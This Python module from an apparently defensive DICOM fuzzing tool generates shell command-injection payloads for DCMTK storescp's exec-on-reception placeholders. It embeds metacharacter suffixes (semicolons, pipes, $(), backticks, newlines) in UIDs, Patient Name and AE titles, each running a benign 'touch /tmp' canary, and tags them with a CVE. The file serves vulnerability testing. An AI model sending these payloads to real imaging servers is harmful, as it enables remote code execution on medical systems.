# SPDX-License-Identifier: GPL-2.0-only
from ._common import *

from ._injection import _injection_base_dataset, _payload_lookup

# =============================================================================
# Command Injection Attacks - shell metacharacters in storescp exec placeholders
# =============================================================================

class CommandInjectionAttacks:
    """
    Shell command injection via storescp's execution-option placeholders
    (DCMTK issue #1194, CVE-2026-5663).

    ``storescp`` substitutes attacker-controlled DICOM values into a command
    run through ``/bin/sh -c`` whenever ``--exec-on-reception`` (``-xcr``) or
    ``--exec-on-eostudy`` (``-xcs``) is configured:

        #f  <- received file name -- derived from SOP Instance UID (0008,0018)
        #p  <- received path      -- derived from Study Instance UID (0020,000D)
                                     with --sort-on-study-uid (-su), or from
                                     Patient Name (0010,0010) with
                                     --sort-on-patientname (-sp)
        #r  <- reverse-DNS name of the calling SCU's host

    DCMTK added allowlist sanitisation for the AE-title placeholders #a/#c in
    Feb 2024 (issue #1109) but not for #f/#p/#r. An unauthenticated SCU that
    embeds shell metacharacters in these fields achieves RCE on the storescp
    host; a hardened storescp must strip or reject them.

    The #r vector depends on the SCU host's reverse-DNS record, not on the
    DICOM object, so it is documented here but not emitted as a payload.

    Pure payload generators - no network I/O. Deliver with
    ``deliver.send_cstore`` so the crafted UID also reaches the C-STORE
    command set; ``metadata`` carries the matching sop_class_uid /
    sop_instance_uid.
    """

    # Benign proof-of-concept canary: creates a marker file, destroys nothing.
    _CANARY = '/tmp/c-scare-rce'
    # Compact canary so #a / #c AE-title payloads fit inside the 16-byte
    # A-ASSOCIATE-RQ Calling/Called AE Title field.
    _AE_CANARY = '/tmp/a'

    # (id, injected suffix, description) - shell metacharacters left
    # unsanitised on the #f / #p / #r placeholders.
    _SHELL_PAYLOADS = [
        ('semicolon',   '; touch ' + _CANARY + ' ;',  'command separator'),
        ('pipe',        '| touch ' + _CANARY,         'pipe to a second command'),
        ('subshell',    '$(touch ' + _CANARY + ')',   'command substitution'),
        ('backtick',    '`touch ' + _CANARY + '`',    'backtick substitution'),
        ('logical_and', '&& touch ' + _CANARY,        'conditional chaining'),
        ('newline',     '\ntouch ' + _CANARY + '\n',  'newline-injected command'),
        ('redirect',    '> ' + _CANARY,               'output redirection'),
    ]

    # (id, 16-byte-compatible AE value, description) for #a / #c placeholders
    # in DCMTK <= 3.6.8 (prior to Feb 2024 issue #1109 allowlist fix).
    _AE_SHELL_PAYLOADS = [
        ('semicolon', ';touch ' + _AE_CANARY + ';', '16-byte AE command separator'),
        ('subshell',  '$(touch ' + _AE_CANARY + ')', '16-byte AE command substitution'),
        ('backtick',  '`touch ' + _AE_CANARY + '`',  '16-byte AE backtick substitution'),
    ]

    @classmethod
    def _lookup(cls, payload_id: str) -> Tuple[str, str]:
        """Return (suffix, description) for a shell payload id."""
        return _payload_lookup(cls._SHELL_PAYLOADS, payload_id, 'shell payload')

    @classmethod
    def _lookup_ae(cls, payload_id: str) -> Tuple[str, str]:
        """Return (ae_value, description) for a 16-byte AE shell payload id."""
        return _payload_lookup(cls._AE_SHELL_PAYLOADS, payload_id, 'AE shell payload')

    @classmethod
    def sop_instance_uid_injection(cls, payload_id: str = 'semicolon') -> AttackResult:
        """Shell metacharacters in SOP Instance UID - storescp #f placeholder."""
        suffix, note = cls._lookup(payload_id)
        malicious = DEFAULT_SOP_INSTANCE_UID + suffix
        ds = _injection_base_dataset()
        ds[0x00080018] = Element(0x0008, 0x0018, 'UI', malicious)
        return AttackResult(
            name=f'cmd_injection_sop_uid_{payload_id}',
            category='command_injection',
            payload=ds.encode(),
            description=f'SOP Instance UID carries a {note}',
            expected_behavior='storescp must sanitise shell metacharacters '
                              'before substituting the #f placeholder',
            metadata={
                'cve': 'CVE-2026-5663',
                'dcmtk_issue': 1194,
                'placeholder': '#f',
                'requires_option': '--exec-on-reception / --exec-on-eostudy',
                'target_field': '(0008,0018) SOP Instance UID',
                'shell_payload': suffix,
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': malicious,
            },
        )

    @classmethod
    def study_instance_uid_injection(cls, payload_id: str = 'semicolon') -> AttackResult:
        """Shell metacharacters in Study Instance UID - storescp #p placeholder.

        Reached when storescp also runs with --sort-on-study-uid (-su), which
        names the per-study subdirectory after the Study Instance UID.
        """
        suffix, note = cls._lookup(payload_id)
        malicious = '1.2.3.4.5.1' + suffix
        ds = _injection_base_dataset()
        ds[0x0020000D] = Element(0x0020, 0x000D, 'UI', malicious)
        return AttackResult(
            name=f'cmd_injection_study_uid_{payload_id}',
            category='command_injection',
            payload=ds.encode(),
            description=f'Study Instance UID carries a {note}',
            expected_behavior='storescp must sanitise shell metacharacters '
                              'before substituting the #p placeholder',
            metadata={
                'cve': 'CVE-2026-5663',
                'dcmtk_issue': 1194,
                'placeholder': '#p',
                'requires_option': '--exec-on-* with --sort-on-study-uid (-su)',
                'target_field': '(0020,000D) Study Instance UID',
                'shell_payload': suffix,
                'study_instance_uid': malicious,
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': DEFAULT_SOP_INSTANCE_UID,
            },
        )

    @classmethod
    def patient_name_injection(cls, payload_id: str = 'semicolon') -> AttackResult:
        """Shell metacharacters in Patient Name - storescp #p placeholder.

        Reached when storescp also runs with --sort-on-patientname (-sp),
        which names the per-patient subdirectory after the Patient Name.
        """
        suffix, note = cls._lookup(payload_id)
        malicious = 'Doe^John' + suffix
        ds = _injection_base_dataset()
        ds[0x00100010] = Element(0x0010, 0x0010, 'PN', malicious)
        return AttackResult(
            name=f'cmd_injection_patient_name_{payload_id}',
            category='command_injection',
            payload=ds.encode(),
            description=f'Patient Name carries a {note}',
            expected_behavior='storescp must sanitise shell metacharacters '
                              'before substituting the #p placeholder',
            metadata={
                'cve': 'CVE-2026-5663',
                'dcmtk_issue': 1194,
                'placeholder': '#p',
                'requires_option': '--exec-on-* with --sort-on-patientname (-sp)',
                'target_field': '(0010,0010) Patient Name',
                'shell_payload': suffix,
                'patient_name': malicious,
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': DEFAULT_SOP_INSTANCE_UID,
            },
        )

    @classmethod
    def calling_ae_injection(cls, payload_id: str = 'semicolon') -> AttackResult:
        """Shell metacharacters in Calling AE Title - storescp #a placeholder.

        In DCMTK <= 3.6.8 (including 3.6.6, before Feb 2024 issue #1109),
        ``storescp`` substitutes ``callingAETitle`` into ``#a`` without
        sanitisation, and remains reachable even when ``--timenames`` (``-tn``)
        replaces the ``#f`` filename placeholder.
        """
        malicious, note = cls._lookup_ae(payload_id)
        ds = _injection_base_dataset()
        return AttackResult(
            name=f'cmd_injection_calling_ae_{payload_id}',
            category='command_injection',
            payload=ds.encode(),
            description=f'Calling AE Title (#a) carries a {note}',
            expected_behavior='storescp must sanitise shell metacharacters '
                              'in Calling AE Title before substituting #a',
            metadata={
                'cve': 'CVE-2026-5663',
                'dcmtk_issue': 1109,
                'placeholder': '#a',
                'requires_option': '--exec-on-reception / --exec-on-eostudy',
                'target_field': 'Calling AE Title',
                'calling_ae_title': malicious,
                'shell_payload': malicious,
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': DEFAULT_SOP_INSTANCE_UID,
            },
        )

    @classmethod
    def called_ae_injection(cls, payload_id: str = 'semicolon') -> AttackResult:
        """Shell metacharacters in Called AE Title - storescp #c placeholder.

        In DCMTK <= 3.6.8 (including 3.6.6, before Feb 2024 issue #1109),
        promiscuous ``storescp`` substitutes ``calledAETitle`` into ``#c``
        without sanitisation.
        """
        malicious, note = cls._lookup_ae(payload_id)
        ds = _injection_base_dataset()
        return AttackResult(
            name=f'cmd_injection_called_ae_{payload_id}',
            category='command_injection',
            payload=ds.encode(),
            description=f'Called AE Title (#c) carries a {note}',
            expected_behavior='storescp must sanitise shell metacharacters '
                              'in Called AE Title before substituting #c',
            metadata={
                'cve': 'CVE-2026-5663',
                'dcmtk_issue': 1109,
                'placeholder': '#c',
                'requires_option': '--exec-on-reception / --exec-on-eostudy',
                'target_field': 'Called AE Title',
                'called_ae_title': malicious,
                'shell_payload': malicious,
                'sop_class_uid': SECONDARY_CAPTURE_SOP_CLASS_UID,
                'sop_instance_uid': DEFAULT_SOP_INSTANCE_UID,
            },
        )

    @classmethod
    def all(cls) -> Generator[AttackResult, None, None]:
        """Yield every command-injection attack payload."""
        # #f - the SOP Instance UID is always attacker-controlled: full sweep.
        for pid, _suffix, _note in cls._SHELL_PAYLOADS:
            yield cls.sop_instance_uid_injection(pid)
        # #p via Study Instance UID (needs --sort-on-study-uid).
        for pid in ('semicolon', 'subshell', 'backtick'):
            yield cls.study_instance_uid_injection(pid)
        # #p via Patient Name (needs --sort-on-patientname).
        for pid in ('semicolon', 'subshell', 'newline'):
            yield cls.patient_name_injection(pid)
        # #a / #c via 16-byte Calling / Called AE Title (DCMTK 3.6.6 / issue #1109).
        for pid, _val, _note in cls._AE_SHELL_PAYLOADS:
            yield cls.calling_ae_injection(pid)
        for pid, _val, _note in cls._AE_SHELL_PAYLOADS:
            yield cls.called_ae_injection(pid)
